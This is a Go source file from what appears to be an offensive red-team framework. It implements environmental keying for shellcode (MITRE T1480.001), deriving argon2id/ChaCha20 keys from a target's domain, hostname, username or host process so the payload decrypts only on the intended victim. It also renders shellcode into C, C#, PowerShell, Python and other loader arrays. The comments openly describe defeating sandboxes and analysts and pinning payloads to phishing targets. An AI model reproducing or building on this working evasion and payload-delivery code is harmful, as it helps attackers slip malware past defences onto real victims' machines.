// Package shellcode prepares operator-supplied shellcode for delivery: output
// formats, and encryption under a key that only exists on the target
// (T1480.001, Execution Guardrails: Environmental Keying).
//
// WHAT THIS IS NOT. It does not GENERATE position-independent code. Turning an
// EXE, a DLL or a .NET assembly into shellcode is what Donut and its forks do,
// and reimplementing that in Go would produce a worse Donut — the PE mapper,
// the API hashing and the CLR hosting are the hard parts and they are already
// solved there. pkg/fritter drives one of those forks instead. This package is
// everything that happens to shellcode AFTER it exists.
//
// # Why keying-derived encryption, and what it actually buys
//
// The build engine's shellcode path masks its payload with RC4 under a single
// hardcoded constant ("sync-mesh/loader/rc4/v1"), and pkg/loaderpack says so
// plainly: "the key is baked into the loader that ships alongside the payload,
// so anyone who holds the loader can recover the plaintext". That is honest
// about what it is — an anti-signature measure — and it has two consequences
// worth separating:
//
//   - every artefact the project builds is masked with the SAME key, which is
//     itself a static indicator, and
//   - a sandbox that runs the loader gets the plaintext, because the loader
//     carries everything it needs.
//
// The project's keying gates (pkg/evasion) address the second by REFUSING to
// run off-target. But a gate is a branch, and a branch can be patched: an
// analyst who flips one jump has the payload. A KEY is different. If the
// decryption key is derived from facts that only exist on the target, there is
// nothing to patch — the ciphertext cannot be opened anywhere else, by anyone,
// including the operator who built it.
//
// # The honest limits, which decide whether this is worth using
//
//   - IT IS ONLY AS STRONG AS THE FACTS ARE UNGUESSABLE. "domain = contoso.com"
//     is public. A hostname follows a naming scheme. If the chosen facts are
//     guessable, an analyst guesses them and the argon2 cost is the only
//     obstacle left — which is why the KDF is deliberately slow and why Strength
//     reports an estimate instead of a promise.
//   - THE RECIPE TRAVELS WITH THE CIPHERTEXT. The loader has to know WHICH
//     facts to collect, so the artefact names the fact TYPES. An analyst learns
//     that the domain and the username are used; they do not learn the values.
//   - THERE IS NO RECOVERY. Get a fact wrong — a trailing dot on the domain, a
//     hostname that the target reports in a different case — and the payload is
//     simply not decryptable. The normalisation below is therefore part of the
//     contract and is tested, not incidental.
//   - IT DOES NOT HIDE THE LOADER. Whatever unpacks this is still code on disk
//     or in memory, and this package has nothing to say about that.
package shellcode

import (
	"crypto/rand"
	"encoding/base64"
	"errors"
	"fmt"
	"strings"

	"golang.org/x/crypto/argon2"
	"golang.org/x/crypto/chacha20poly1305"
)

// FactKind is one environmental fact a key can be derived from.
type FactKind string

const (
	// FactDomain is the AD domain the host is joined to, lower-cased with any
	// trailing dot removed.
	FactDomain FactKind = "domain"
	// FactHostname is the machine name, lower-cased and stripped of its domain
	// suffix — a host reports "WS01" or "ws01.contoso.com" depending on who is
	// asking, and those must derive the same key.
	FactHostname FactKind = "hostname"
	// FactUsername is the account, lower-cased, without a DOMAIN\ prefix or a
	// @domain suffix.
	FactUsername FactKind = "username"
	// FactProcess is the name of the process the loader expects to run inside,
	// lower-cased, without a directory or an .exe suffix.
	FactProcess FactKind = "process"
)

// Facts lists the kinds in a stable order, with what each is worth.
func Facts() []struct{ Key, Label, Note string } {
	return []struct{ Key, Label, Note string }{
		{string(FactDomain), "AD domain",
			"The strongest of the four in practice, because it gates a whole sandbox estate at once — " +
				"and the weakest as a secret, because it is usually public. Use it to scope, not to protect."},
		{string(FactHostname), "hostname",
			"Pins the payload to ONE machine, which is the tightest scope available here. Corporate " +
				"naming schemes are predictable, so its value is the narrowing rather than the entropy."},
		{string(FactUsername), "username",
			"Pins to one account. Useful when the lure targets a named person; worthless if the mail " +
				"went to a shared mailbox."},
		{string(FactProcess), "host process",
			"Requires the loader to be running inside a specific image name. Cheap to satisfy once " +
				"known, so it is a scope control rather than a secret — but it does defeat a sandbox " +
				"that detonates the file directly."},
	}
}

// Recipe is what the loader needs in order to rebuild the key: which facts, in
// which order, and the salt. It carries no VALUES.
type Recipe struct {
	Kinds []FactKind `json:"kinds"`
	Salt  []byte     `json:"salt"`
}

// argon2id parameters.
//
// The same shape as pkg/keyderiv's, and for a sharper reason here: this is the
// only thing standing between a guessable fact and the plaintext. 64 MiB and 4
// passes costs the loader a few hundred milliseconds ONCE, and costs an
// attacker that much per guess — which is what turns "the hostname follows a
// scheme" from a lookup into a campaign.
const (
	argonTime    = 4
	argonMemory  = 64 * 1024 // KiB => 64 MiB
	argonThreads = 2
	keyLen       = chacha20poly1305.KeySize
	saltLen      = 16
)

// magic marks an encrypted blob so a loader can recognise it. Deliberately not
// a word: "RDSC" in a payload is a string an analyst greps for.
var magic = [4]byte{0x52, 0x1D, 0x5C, 0x01}

// NormaliseFact canonicalises one fact value.
//
// EVERY RULE HERE IS A BUG THAT WOULD OTHERWISE BE UNDEBUGGABLE. The operator
// types a value at build time and the loader reads one at run time, from a
// different API, and the two have to agree exactly or there is no payload and
// no error message worth reading. Windows reports a domain with and without a
// trailing dot, a hostname with and without its suffix, and a username as
// DOMAIN\user, user@domain or user depending on which call was made.
func NormaliseFact(k FactKind, v string) string {
	v = strings.ToLower(strings.TrimSpace(v))
	switch k {
	case FactDomain:
		return strings.TrimSuffix(v, ".")
	case FactHostname:
		// The short name: a host answers "ws01" to one API and
		// "ws01.contoso.com" to another.
		if i := strings.IndexByte(v, '.'); i > 0 {
			v = v[:i]
		}
		return v
	case FactUsername:
		if i := strings.LastIndexByte(v, '\\'); i >= 0 {
			v = v[i+1:]
		}
		if i := strings.IndexByte(v, '@'); i > 0 {
			v = v[:i]
		}
		return v
	case FactProcess:
		if i := strings.LastIndexAny(v, `\/`); i >= 0 {
			v = v[i+1:]
		}
		return strings.TrimSuffix(v, ".exe")
	}
	return v
}

// DeriveKey stretches the normalised facts into a key.
//
// The facts are joined with a NUL so no pair of values can collide with a
// different pair — ("ab","c") and ("a","bc") must not derive the same key — and
// each is prefixed with its KIND so that moving a value from one field to
// another changes the result.
func DeriveKey(r Recipe, values map[FactKind]string) ([]byte, error) {
	if len(r.Kinds) == 0 {
		return nil, errors.New("shellcode: no facts in the recipe — there would be nothing to derive from")
	}
	if len(r.Salt) != saltLen {
		return nil, fmt.Errorf("shellcode: salt is %d bytes, want %d", len(r.Salt), saltLen)
	}
	var b strings.Builder
	for _, k := range r.Kinds {
		v, ok := values[k]
		if !ok {
			return nil, fmt.Errorf("shellcode: the recipe needs %q and it was not supplied", k)
		}
		n := NormaliseFact(k, v)
		if n == "" {
			return nil, fmt.Errorf("shellcode: %q normalised to an empty string, which would "+
				"silently weaken the key", k)
		}
		b.WriteString(string(k))
		b.WriteByte(0)
		b.WriteString(n)
		b.WriteByte(0)
	}
	return argon2.IDKey([]byte(b.String()), r.Salt, argonTime, argonMemory, argonThreads, keyLen), nil
}

// Sealed is an encrypted payload plus the recipe needed to open it on target.
type Sealed struct {
	Blob   []byte
	Recipe Recipe
}

// Seal encrypts shellcode under a key derived from the given facts.
//
// Layout: magic | version | nfacts | (len,kind)* | salt | nonce | ciphertext.
// The recipe is INSIDE the blob and is authenticated as additional data, so an
// analyst cannot swap a four-fact recipe for a one-fact one and re-derive.
func Seal(sc []byte, kinds []FactKind, values map[FactKind]string) (*Sealed, error) {
	if len(sc) == 0 {
		return nil, errors.New("shellcode: nothing to seal")
	}
	if len(kinds) == 0 {
		return nil, errors.New("shellcode: pick at least one fact, or there is no keying at all")
	}
	seen := map[FactKind]bool{}
	for _, k := range kinds {
		if seen[k] {
			return nil, fmt.Errorf("shellcode: %q listed twice; a repeated fact adds no entropy "+
				"and doubles the chance of a normalisation mismatch", k)
		}
		seen[k] = true
	}

	salt := make([]byte, saltLen)
	if _, err := rand.Read(salt); err != nil {
		return nil, fmt.Errorf("shellcode: salt: %w", err)
	}
	r := Recipe{Kinds: kinds, Salt: salt}

	key, err := DeriveKey(r, values)
	if err != nil {
		return nil, err
	}
	aead, err := chacha20poly1305.New(key)
	if err != nil {
		return nil, err
	}
	nonce := make([]byte, aead.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return nil, fmt.Errorf("shellcode: nonce: %w", err)
	}

	hdr := header(r)
	ct := aead.Seal(nil, nonce, sc, hdr)

	blob := make([]byte, 0, len(hdr)+len(nonce)+len(ct))
	blob = append(blob, hdr...)
	blob = append(blob, nonce...)
	blob = append(blob, ct...)
	return &Sealed{Blob: blob, Recipe: r}, nil
}

// Open reverses Seal. Present so the format has exactly one definition and the
// round trip is testable — the real opener is the loader on the target.
func Open(blob []byte, values map[FactKind]string) ([]byte, error) {
	r, hdrLen, err := parseHeader(blob)
	if err != nil {
		return nil, err
	}
	key, err := DeriveKey(*r, values)
	if err != nil {
		return nil, err
	}
	aead, err := chacha20poly1305.New(key)
	if err != nil {
		return nil, err
	}
	ns := aead.NonceSize()
	if len(blob) < hdrLen+ns+aead.Overhead() {
		return nil, errors.New("shellcode: blob is truncated")
	}
	nonce := blob[hdrLen : hdrLen+ns]
	// AUTHENTICATED, which is the point: a wrong fact fails HERE with a clear
	// error instead of handing a loader plausible-looking garbage that it jumps
	// into. Unauthenticated encryption would turn a typo in a hostname into a
	// crash on the target with no explanation.
	pt, err := aead.Open(nil, nonce, blob[hdrLen+ns:], blob[:hdrLen])
	if err != nil {
		return nil, errors.New("shellcode: the facts did not derive the key — this host is not " +
			"the target, or a value differs from the one used at build time")
	}
	return pt, nil
}

func header(r Recipe) []byte {
	b := make([]byte, 0, 8+len(r.Kinds)*12+saltLen)
	b = append(b, magic[:]...)
	b = append(b, 1) // version
	b = append(b, byte(len(r.Kinds)))
	for _, k := range r.Kinds {
		b = append(b, byte(len(k)))
		b = append(b, []byte(k)...)
	}
	b = append(b, r.Salt...)
	return b
}

func parseHeader(b []byte) (*Recipe, int, error) {
	if len(b) < 6 || [4]byte{b[0], b[1], b[2], b[3]} != magic {
		return nil, 0, errors.New("shellcode: not a sealed blob")
	}
	if b[4] != 1 {
		return nil, 0, fmt.Errorf("shellcode: blob version %d is not supported", b[4])
	}
	n := int(b[5])
	if n == 0 || n > 16 {
		return nil, 0, fmt.Errorf("shellcode: %d facts in the header is not plausible", n)
	}
	off := 6
	r := &Recipe{}
	for i := 0; i < n; i++ {
		if off >= len(b) {
			return nil, 0, errors.New("shellcode: header is truncated")
		}
		l := int(b[off])
		off++
		if l == 0 || off+l > len(b) {
			return nil, 0, errors.New("shellcode: header is truncated")
		}
		r.Kinds = append(r.Kinds, FactKind(b[off:off+l]))
		off += l
	}
	if off+saltLen > len(b) {
		return nil, 0, errors.New("shellcode: header is truncated")
	}
	r.Salt = b[off : off+saltLen]
	return r, off + saltLen, nil
}

// Strength is a rough guess at how much an attacker has to do, and is reported
// as a guess.
//
// NOT A SECURITY ARGUMENT. There is no honest way to put a number on "how hard
// is it to guess this company's hostname scheme" — the estimate below counts
// the facts and names the weakest one, so the operator reads a sentence about
// their own environment rather than a bit count that invites trust.
func Strength(kinds []FactKind, values map[FactKind]string) string {
	if len(kinds) == 0 {
		return "no keying: the payload opens anywhere"
	}
	var weak []string
	for _, k := range kinds {
		switch k {
		case FactDomain:
			weak = append(weak, "the domain is usually public")
		case FactHostname:
			if v := NormaliseFact(k, values[k]); len(v) <= 6 {
				weak = append(weak, "the hostname is short and probably follows a scheme")
			}
		case FactProcess:
			weak = append(weak, "the host process is a small, guessable set")
		}
	}
	s := fmt.Sprintf("%d fact(s), stretched with argon2id at 64 MiB — roughly a few hundred "+
		"milliseconds per guess", len(kinds))
	if len(weak) > 0 {
		return s + ". Weak links: " + strings.Join(weak, "; ") +
			". The strength here is the NARROWING, not the entropy: this stops a sandbox, not an analyst who knows the target."
	}
	return s + ". No obviously guessable fact among them, which is the best this can claim — " +
		"it is still a guessability argument, not a key-size one."
}

// Notes is the honesty surface for a card.
func Notes() []string {
	return []string{
		"This does NOT generate position-independent code. Turning an EXE/DLL/.NET assembly into shellcode is Donut's job (and pkg/fritter drives a fork of it); everything here happens to shellcode that already exists.",
		"KEYING IS ONLY AS STRONG AS THE FACTS ARE UNGUESSABLE. A domain is usually public and a hostname usually follows a scheme — so what this reliably defeats is an automated sandbox, not an analyst who knows the target.",
		"THE RECIPE TRAVELS WITH THE CIPHERTEXT, because the loader has to know which facts to collect. An analyst learns that the domain and username are used; they do not learn the values.",
		"THERE IS NO RECOVERY. A value that differs from the one used at build time — a trailing dot, a long-vs-short hostname — means the payload does not decrypt. Normalisation handles the known shapes and is tested; an unknown shape is a lost delivery.",
		"IT SAYS NOTHING ABOUT THE LOADER. Whatever decrypts this is still code on disk or in memory, and it has to collect the facts, which is itself behaviour an EDR can see (T1480.001 is a documented technique, not a blind spot).",
		"The existing Nim loader path is UNCHANGED and still uses its hardcoded RC4 constant (see pkg/loaderpack's own threat-model note). This is a separate path, not a fix to that one — the Nim loader is compiled against that key.",
	}
}

// ── output formats ───────────────────────────────────────────────────────────

// Format names a byte-array rendering. The numbers match Fritter's -f flag so
// the two tools describe the same thing with the same word.
type Format string

const (
	FormatBin        Format = "bin"
	FormatBase64     Format = "base64"
	FormatC          Format = "c"
	FormatRuby       Format = "ruby"
	FormatPython     Format = "python"
	FormatPowerShell Format = "powershell"
	FormatCSharp     Format = "csharp"
	FormatHex        Format = "hex"
)

// Formats lists the renderings with Fritter's own numbering, so an operator who
// has used `-f 7` finds the same thing here under the same name.
func Formats() []struct {
	Key, Label string
	Fritter    int
} {
	return []struct {
		Key, Label string
		Fritter    int
	}{
		{string(FormatBin), "raw bytes (.bin)", 1},
		{string(FormatBase64), "base64", 2},
		{string(FormatC), "C array", 3},
		{string(FormatRuby), "Ruby array", 4},
		{string(FormatPython), "Python bytes", 5},
		{string(FormatPowerShell), "PowerShell byte[]", 6},
		{string(FormatCSharp), "C# byte[]", 7},
		{string(FormatHex), "hex string", 8},
	}
}

// Render formats a byte slice.
//
// LINE-WRAPPED AT 16 BYTES for the array formats, which is not cosmetic: a
// single 200 KB line breaks editors, breaks diffs, and in PowerShell exceeds
// limits that produce an error an operator then has to diagnose.
func Render(b []byte, f Format, varName string) (string, error) {
	if len(b) == 0 {
		return "", errors.New("shellcode: nothing to render")
	}
	if varName == "" {
		varName = "buf"
	}
	if !validIdent(varName) {
		return "", fmt.Errorf("shellcode: %q is not a usable variable name", varName)
	}
	switch Format(strings.ToLower(string(f))) {
	case FormatBin, "":
		return string(b), nil
	case FormatBase64:
		return base64.StdEncoding.EncodeToString(b), nil
	case FormatHex:
		var s strings.Builder
		for _, x := range b {
			fmt.Fprintf(&s, "%02x", x)
		}
		return s.String(), nil
	case FormatC:
		return arrayLit(b, "unsigned char "+varName+"[] = {", "0x%02x", "};", 16), nil
	case FormatCSharp:
		return arrayLit(b, "byte[] "+varName+" = new byte[] {", "0x%02x", "};", 16), nil
	case FormatRuby:
		return arrayLit(b, varName+" = [", "0x%02x", "].pack(\"C*\")", 16), nil
	case FormatPython:
		return pyLit(b, varName), nil
	case FormatPowerShell:
		return arrayLit(b, "[Byte[]] $"+varName+" = ", "0x%02x", "", 16), nil
	}
	return "", fmt.Errorf("shellcode: unknown format %q", f)
}

func arrayLit(b []byte, open, verb, close string, per int) string {
	var s strings.Builder
	s.WriteString(open)
	for i, x := range b {
		if i%per == 0 {
			s.WriteString("\n    ")
		}
		fmt.Fprintf(&s, verb, x)
		if i != len(b)-1 {
			s.WriteString(",")
		}
	}
	s.WriteString("\n")
	s.WriteString(close)
	s.WriteString("\n")
	return s.String()
}

func pyLit(b []byte, name string) string {
	var s strings.Builder
	s.WriteString(name + " = (\n")
	for i := 0; i < len(b); i += 16 {
		end := i + 16
		if end > len(b) {
			end = len(b)
		}
		s.WriteString(`    b"`)
		for _, x := range b[i:end] {
			fmt.Fprintf(&s, `\x%02x`, x)
		}
		s.WriteString("\"\n")
	}
	s.WriteString(")\n")
	return s.String()
}

func validIdent(s string) bool {
	if s == "" || len(s) > 64 {
		return false
	}
	for i, r := range s {
		ok := r == '_' || (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (i > 0 && r >= '0' && r <= '9')
		if !ok {
			return false
		}
	}
	return true
}
